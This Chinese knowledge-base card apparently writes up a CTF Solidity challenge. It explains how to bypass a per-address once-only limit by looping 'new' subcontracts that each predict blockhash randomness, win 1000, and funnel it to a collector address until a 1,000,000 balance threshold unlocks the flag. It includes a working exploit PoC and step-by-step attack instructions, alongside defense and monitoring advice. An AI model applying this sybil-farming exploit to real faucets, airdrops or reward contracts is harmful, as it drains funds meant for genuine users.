---
id: blockchain-solidity-address-once-limit-new-subcontract-sybil-farm
title: 每地址一次性限额用循环 new 子合约绕过：每个新合约地址各薅一份再转账归集，单地址凑满 1,000,000 余额门槛
type: scenario
domain: blockchain
path: blockchain/solidity
technique: per-address-once-limit-new-contract-sybil-farm
tags:
- blockchain
- solidity
- evm
- business-logic
- sybil
- new-contract
- threshold
- ctf
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1312
  verified_at: '2026-12-15T22:03:02+08:00'
  notes: 已对照原文与 6 张截图核对：profit 置 status=1 且 balance+10、bet 需 balance>=10 且 status<2、扣 10 后以 uint(blockhash(block.number-1))%3 与 arg0 比对、猜中 +1000 且无论胜负 status=2、未命名转账函数（selector 0xf0d25268）仅校验 b<=balance[msg.sender] 即可向任意地址转账、payforflag 仅判 balance[msg.sender]>=1000000，均与反编译代码一致；循环 new 1000 个新子合约各薅 1000 归集到收集地址凑满 1,000,000 的整链路在 Ropsten 跑通。原文为 Solidity 0.4.23 合约题，未标注受影响版本区间，不设 affected_versions；无 CVE；无 sources 字段。
url: /docs/blockchain/solidity/blockchain-solidity-address-once-limit-new-subcontract-sybil-farm/
draft: false
kb_aliases:
- 每地址限额新合约绕过
- 新合约地址薅羊毛
- 多合约归集余额凑阈值
- status 一次性限制绕过
- sybil 子合约批量薅
---

## 一句话结论

合约把“每个地址只能领/操作一次”记在 `status[msg.sender]` 之类的按地址映射里，而最终奖励门槛只校验单个地址的 `balance[msg.sender] >= 1000000` 且允许任意地址间转账：攻击合约在循环里每次 `new` 一个全新子合约（地址全新、status 初值 0）各薅一份 1000 并转给收集地址，1000 个地址归集后收集地址单址余额达标即可调用 `payforflag` 触发发旗事件。

## 原理

- 目标合约的“反薅羊毛”设计完全绑定在地址维度：`profit()` 检查 `status[msg.sender] == 0` 后 `balance[msg.sender] += 10` 并置 `status = 1`；`bet(arg0)` 要求 `status[msg.sender] < 2` 且 `balance[msg.sender] >= 10`，先扣 10，再拿 `uint(blockhash(block.number - 1)) % 3` 与 `arg0` 比较——猜中 `balance += 1000`，猜错不加，且无论胜负都把 `status = 2`。同一地址只有一次 `profit` 和一次 `bet` 机会，单地址最多 1000。
- `msg.sender` 可以是任意新部署的合约地址：EVM 上 `new SubContract()`（CREATE）的地址由创建者地址与 nonce 确定性派生，同一笔交易里可循环创建任意多个，每个子合约都是 `status = 0`、`balance = 0` 的“新用户”。因此按地址的限次标记不是反女巫措施，只是给攻击者增加了每次 `new` 的 gas 成本。
- 未命名的转账函数 `func_048F(address a, uint b)`（选择器 `0xf0d25268`）只校验 `b <= balance[msg.sender]`，随后 `balance[msg.sender] -= b`、`balance[a] += b`，没有白名单、冷却或归属检查，允许把无数子地址各自赚到的 1000 归集到同一个收集地址。
- 最终判定 `payforflag` 只检查 `balance[msg.sender] >= 1000000`（非 owner 随后把余额清零、转走合约余额并 emit `sendflag`）。门槛是“单地址余额”而非独立身份或全局唯一性，于是 1000 个新合约地址 × 1000 = 1,000,000 刚好跨过；而因为每个子合约的 `bet` 只有一次机会（猜错即 `status = 2` 作废），攻击合约需在同一交易内用同一 `blockhash(block.number - 1) % 3` 复算答案保证每地址必赢（同 sink 的随机数预测见关联卡）。
- 成立根源：限次状态以地址为 key（新地址零成本批量产生），收益却可自由转账聚合，且最终门槛又回到单地址余额——三者组合使按地址限次形同虚设。

## 触发条件

- 目标以 `mapping(address => ...)` 记录每地址一次的资格/次数（status/claimed 等），且初始值为 0。
- 最终判定门槛基于单个地址的余额/持仓（`balance[msg.sender] >= 阈值`）或按地址发放的收益。
- 存在可从任意地址向任意地址转移余额的函数（转账/兑换/提现给第三方）。
- 攻击者能在合约中循环 `new` 子合约并驱动其调用目标（每个子合约都是新地址）；无此能力则只能预先准备大量 EOA 并逐个操作。
- 若单地址机会有限（如本例猜错即作废），还需要一条保证每次必赢的路径（本例为可预测的 blockhash 随机数）。

## 利用步骤

1. 读源码/反编译源码确认四条：`profit()` 给 10 且置 status=1；`bet()` 需 status<2 且 balance>=10，扣 10 后猜中 +1000、无论胜负 status=2；`func_048F(address,uint)` 可向任意地址转账；`payforflag` 只判 `balance[msg.sender] >= 1000000`。
2. 写子合约 midContract：`process()` 依次调 `target.profit()`、`guess = uint(blockhash(block.number - 1)) % 3`、`target.bet(guess)`——同一交易内前块哈希已确定，复算即必中，余额变 1000；`transfer(to, 1000)` 用 `target.call(bytes4(0xf0d25268), to, 1000)` 调未命名转账函数把 1000 转给收集地址（可再 `selfdestruct`）。
3. 写主合约 `ffff()`：`for (i = 0; i < 1000; i++) { midContract m = new midContract(); m.process(); m.transfer(collector, 1000); }`，一次创建 1000 个新地址；可分多笔交易/多次循环执行。
4. 收集地址余额累计到 1,000,000 后，从收集地址调用 `payforflag(md5(teamtoken), base64(email))`：require 通过，触发 `sendflag` 事件拿到 flag。
5. 调试：先在 Remix 单独调一次 `mid.process()`，观察 `balance` 0→1000、`status` 0→2，确认预测成功与状态流转，再跑主循环（循环中可见收集地址余额阶梯上升，如 941000→981000）。

## PoC

```solidity
pragma solidity ^0.4.23;

contract babybet {
    mapping(address => uint) public balance;
    mapping(address => uint) public status;
    address owner;
    event sendflag(string md5ofteamtoken, string b64email);
    function profit() {}
    function bet(uint num) {}
    function payforflag(string md5ofteamtoken, string b64email) public {
        require(balance[msg.sender] >= 1000000);
        if (msg.sender != owner) { balance[msg.sender] = 0; }
        owner.transfer(address(this).balance);
        emit sendflag(md5ofteamtoken, b64email);
    }
}

contract midContract {
    babybet target = babybet(TARGET_ADDR);   // 目标合约地址

    function process() public {
        target.profit();                              // status: 0→1, balance: 0→10
        bytes32 guess = blockhash(block.number - 1);   // 前块哈希，同交易内已确定
        uint guess1 = uint(guess) % 3;                 // 与目标 bet 相同的随机数
        target.bet(guess1);                            // 猜中: 扣10后+1000, status=2
    }

    function transfer(address to, uint amount) public {
        bytes4 method = 0xf0d25268;                    // 反编译得到的未命名转账函数 selector
        require(target.call(method, to, amount));      // 把本合约的 1000 转给收集地址
        selfdestruct(msg.sender);                      // 可选
    }
}

contract hack {
    address collector = COLLECTOR_ADDR;                // 收集地址（EOA 或合约）
    function ffff() public {
        for (uint i = 0; i < 1000; i++) {              // 每次 new 都是新地址 = 全新 status=0 账户
            midContract m = new midContract();
            m.process();
            m.transfer(collector, 1000);
        }
    }
}
```

原文在 Ropsten 测试链 Remix 上跑通整条链：每次 `new midContract` 的 `process` + `transfer` 使收集地址余额增加 1000，累计到 1,000,000 后由收集地址调用 `payforflag(md5(teamtoken), base64(email))`，交易日志出现 `sendflag` 事件（topic 对应 md5 与 base64 邮箱两个 string），随后余额因非 owner 清零逻辑变 0。

## 变体与关联

- 变体：若目标不能任意转账（奖励不可转让），则改用大量 EOA/子合约分别持有，各自满足“单地址门槛”去领奖，或寻找 `approve`/兑换等归集路径。
- 变体：最终门槛若只看 `balance[msg.sender]` 而不校验来源，也可用 `selfdestruct` 强制转入 ETH 或外部代币直接灌入凑数。
- 关联：[[blockchain-solidity-blockhash-prev-block-randomness-predict]]（`bet` 的随机数 `blockhash(block.number - 1) % 3` 可同交易复算必中；本卡每个一次性机会的新地址都依赖它保证必赢）。
- 关联：[[blockchain-solidity-unverified-contract-raw-calldata-interaction]]（未命名转账函数由反编译选择器 `0xf0d25268` 手工构造 calldata 调用）。
- 关联：[[blockchain-solidity-airdrop-balance-zero-repeat-claim]]（另一类薅羊毛：单地址借余额清零反复领取；本卡是单地址被 status 锁死后改用批量新合约地址的挂机变体）。
- 真实类比：链上 faucet、空投、推荐/注册奖励若按地址发一次且奖励可转账归集，即可用批量新地址做女巫刷量；按地址限次只有在身份或成本绑定时才有效。

## 检测与防御

- 防御：反女巫不能只靠 `mapping(address => ...)` 每地址一次；应设全局总量上限、按快照（历史余额、Merkle 白名单）或身份（KYC/信用）发放，并对同一交易/区块的新地址领取设限。
- 若门槛必须基于单地址余额，禁止无限制转账归集（加时间锁、白名单、非转让积分），或让奖励直接按独立身份结算而不可转移。
- 审计信号：`status[msg.sender]`/`claimed[msg.sender]` 一次性限制 + `balance[msg.sender] >= 阈值` 最终判定 + 对任意地址开放的 transfer 三件套同现；合约里 `new` 子合约后立即调外部目标的循环写法。
- 监控：同一交易内大量 CREATE 后紧跟对同一目标合约的调用；收集地址余额呈等额阶梯上升；最终兑奖前余额由大量小额转账聚合而成。
